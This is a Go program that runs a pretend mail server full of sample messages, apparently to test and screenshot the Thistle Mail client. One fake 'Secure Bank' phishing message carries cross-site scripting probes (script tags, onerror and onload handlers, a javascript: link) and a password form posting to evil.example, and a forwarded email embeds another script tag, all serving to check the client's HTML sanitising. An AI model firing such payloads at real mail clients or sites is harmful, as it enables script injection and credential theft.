// A pretend mail provider with a few messages in it, for trying the app and taking its pictures.
//
//	go run ./tests/fakemail        then add me@example.com, password "thistle", with the servers it prints
package main

import (
	"bufio"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/Edx-X11/Thistle-Mail/internal/fake"
)

const dot = "iVBORw0KGgoAAAANSUhEUgAAAAoAAAAKCAYAAACNMs+9AAAAFUlEQVR42mNkYPhfz0AEYBxVSF+FABJADveWkH6oAAAAAElFTkSuQmCC"

func main() {
	s, err := fake.New("me@example.com", "thistle", true)
	if err != nil {
		panic(err)
	}
	pic := dot
	if b, err := os.ReadFile("packaging/icons/128.png"); err == nil { // a nicer one, when run from the project's folder
		pic = base64.StdEncoding.EncodeToString(b)
	}
	now := time.Now()
	n := 0
	put := func(box string, ago time.Duration, from, subject, rest string, flags ...string) {
		n++
		t := now.Add(-ago)
		s.Put(box, []byte(fmt.Sprintf("From: %s\nTo: Maddie <me@example.com>\nSubject: %s\nMessage-ID: <%d@demo>\nDate: %s\n%s", from, subject, n, t.Format(time.RFC1123Z), rest)), t, flags...)
	}
	seen := `\Seen`
	many, _ := strconv.Atoi(os.Getenv("MANY")) // MANY=20000 for a mailbox that's been used for years
	for i := many; i > 0; i-- {
		put("INBOX", 80*24*time.Hour+time.Duration(i)*time.Hour, fmt.Sprintf("Person %d <p%d@example.com>", i%300, i%300), fmt.Sprintf("Old message %d", i), fmt.Sprintf("\nThis is what number %d says.\n", i), seen)
	}
	put("INBOX", 70*24*time.Hour, "Old Friend <old@example.org>", "Long time no see", "\nRemember me?\n", seen)
	put("INBOX", 50*time.Hour, "Glasgow Subway <news@subway.example>", "Your summer ticket", "List-ID: Tickets <t.subway.example>\nList-Unsubscribe: <https://subway.example/out>\nContent-Type: text/html; charset=utf-8\n\n<html><head><style>h1{color:#c46b00}</style></head><body><h1>Ride all summer</h1><p>Hello! Your ticket is ready. <a href=\"https://subway.example/t?utm_source=mail&id=7\">See it</a></p><img src=\"https://subway.example/map.png\" width=400 height=200 alt=\"Map\"><img src=\"https://track.example/p.gif\" width=1 height=1></body></html>\n")
	put("INBOX", 30*time.Hour, "Morag MacLeod <morag@example.com>", "Hogmanay at ours?", "\nHi Maddie,\n\nWe're having people round on the 31st. Bring that playlist!\n\nMorag\n", seen)
	put("INBOX", 28*time.Hour, "Euan <euan@example.net>", "Re: Hogmanay at ours?", "In-Reply-To: <3@demo>\nReferences: <3@demo>\n\nI'll bring shortbread. https://example.net/shortbread\n\n> Bring that playlist!\n", `\Flagged`, seen)
	put("INBOX", 9*time.Hour, "=?koi8-r?B?8NLJ18XU?= <priv@example.ru>", "=?utf-8?Q?Gr=C3=BC=C3=9Fe_aus_Dresden?=", "Content-Type: text/plain; charset=koi8-r\nContent-Transfer-Encoding: base64\n\n8NLJ18XU\n")
	put("INBOX", 5*time.Hour, "Secure Bank <alerts@bank-login.example>", "Please confirm your details", "Authentication-Results: mx.example.com; dmarc=fail header.from=bank.example\nReply-To: help@elsewhere.example\nContent-Type: text/html\n\n<p>Dear customer, sign in at <a href=\"https://evil.example/login\">www.bank.example</a> today.</p><script>parent.hacked=1;document.title='hacked'</script><img src=x onerror=\"parent.hacked=1\"><form action=\"https://evil.example\"><input name=pw></form><svg onload=\"parent.hacked=1\"></svg><iframe src=\"https://evil.example\"></iframe><a href=\"javascript:parent.hacked=1\">click</a><div style=\"position:fixed;top:0;background:url(https://evil.example/x)\">x</div>\n")
	put("INBOX", 3*time.Hour, "Studio North <hello@studionorth.example>", "Poster proof, version 3", "Content-Type: multipart/mixed; boundary=m\n\n--m\nContent-Type: multipart/related; boundary=r\n\n--r\nContent-Type: text/html; charset=utf-8\n\n<p>Hi Maddie, here's the third proof. We made the thistle bigger, as you asked.</p><p><img src=\"cid:pic\" width=128 height=128 alt=\"Preview\"></p>\n--r\nContent-Type: image/png; name=\"pic.png\"\nContent-ID: <pic>\nContent-Disposition: inline\nContent-Transfer-Encoding: base64\n\n"+pic+"\n--r--\n--m\nContent-Type: application/pdf; name=\"poster-v3.pdf\"\nContent-Disposition: attachment; filename=\"poster-v3.pdf\"\nContent-Transfer-Encoding: base64\n\n"+base64.StdEncoding.EncodeToString([]byte(strings.Repeat("%PDF-1.4 demo ", 3000)))+"\n--m--\n")
	put("INBOX", 40*time.Minute, "Kirsty <kirsty@example.com>", "Come and test the new room", "X-Thistle-Patch: #coding\n\nWe're trying the new build tonight, come and break it.\n\nCome and chat: #coding in the Patch.\n")
	next := now.AddDate(0, 0, 9)
	put("INBOX", 26*time.Hour, "Isla Reid <isla@example.com>", "Band practice", "MIME-Version: 1.0\nContent-Type: multipart/alternative; boundary=c\n\n--c\n\nAre you free? Bring the good cable.\n--c\nContent-Type: text/calendar; charset=utf-8; method=REQUEST\n\nBEGIN:VCALENDAR\nVERSION:2.0\nMETHOD:REQUEST\nBEGIN:VEVENT\nUID:practice@example.com\nSEQUENCE:1\nSUMMARY:Band practice\nLOCATION:The Old Fruitmarket\\, Glasgow\nDTSTART;TZID=Europe/London:"+next.Format("20060102")+"T190000\nDTEND;TZID=Europe/London:"+next.Format("20060102")+"T213000\nRRULE:FREQ=WEEKLY;COUNT=6\nORGANIZER;CN=Isla Reid:mailto:isla@example.com\nATTENDEE;CN=Isla Reid;PARTSTAT=ACCEPTED:mailto:isla@example.com\nATTENDEE;CN=Maddie;PARTSTAT=NEEDS-ACTION;RSVP=TRUE:mailto:me@example.com\nATTENDEE;CN=Euan;PARTSTAT=ACCEPTED:mailto:euan@example.net\nEND:VEVENT\nEND:VCALENDAR\n--c--\n", seen)
	inner := "From: Glen Hotel <desk@glen.example>\nTo: euan@example.net\nSubject: Your room\nDate: Mon, 02 Nov 2026 10:00:00 +0000\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=i\n\n--i\nContent-Type: text/html\n\n<p>Room 12, <b>two nights</b>.<script>top.hacked=1</script></p>\n--i\nContent-Type: image/png; name=map.png\nContent-Disposition: attachment; filename=map.png\nContent-Transfer-Encoding: base64\n\n" + pic + "\n--i--\n"
	put("INBOX", 40*24*time.Hour, "Euan <euan@example.net>", "Fwd: Your room", "MIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=o\n\n--o\n\nHere's the booking, and a picture.\n--o\nContent-Type: message/rfc822\n\n"+inner+"\n--o\nContent-Type: image/png; name=view.png\nContent-Disposition: attachment; filename=view.png\nContent-Transfer-Encoding: base64\n\n"+pic+"\n--o--\n", seen)
	put("INBOX", 45*24*time.Hour, "Isla Reid <isla@example.com>", "Secret plans", "MIME-Version: 1.0\nContent-Type: multipart/encrypted; protocol=\"application/pgp-encrypted\"; boundary=e\n\n--e\nContent-Type: application/pgp-encrypted\n\nVersion: 1\n--e\nContent-Type: application/octet-stream; name=encrypted.asc\n\n-----BEGIN PGP MESSAGE-----\nabc\n-----END PGP MESSAGE-----\n--e--\n", seen)
	put("INBOX", 12*time.Minute, "Mum <mum@example.org>", "Photos from the loch", "\nFinally got them off the camera. The one with the dog is my favourite. Ring me at the weekend?\n\nLove, Mum\n")
	put("Sent", 20*time.Hour, "Maddie <me@example.com>", "Re: Hogmanay at ours?", "In-Reply-To: <3@demo>\nReferences: <3@demo>\n\nCount me in!\n", seen)
	b, _ := json.Marshal(map[string]int{"imap": s.IMAP, "smtp": s.SMTP})
	fmt.Println(string(b))
	in := bufio.NewScanner(os.Stdin)
	for in.Scan() { // each line: "new Subject" puts a message in, "sent" shows what was sent, "look Folder" what's in one
		c, rest, _ := strings.Cut(in.Text(), " ")
		switch c {
		case "new":
			now = time.Now()
			put("INBOX", 0, "News <news@list.example>", rest, "List-ID: <news.list.example>\n\nHello "+rest+"\n")
		case "from": // "from Kim <kim@x.example>|Subject|Body", and \\n in the last part for more headers before an empty line
			now = time.Now()
			if p := strings.SplitN(rest, "|", 3); len(p) == 3 {
				put("INBOX", 0, p[0], p[1], strings.ReplaceAll(p[2], `\n`, "\n")+"\n")
			}
		case "english": // searches with other letters are turned away from now on, like at Microsoft
			s.ASCII = 1
		case "sent":
			b, _ := json.Marshal(s.Outgoing())
			fmt.Println(string(b))
		case "look":
			b, _ := json.Marshal(s.Look(rest))
			fmt.Println(string(b))
		}
	}
}
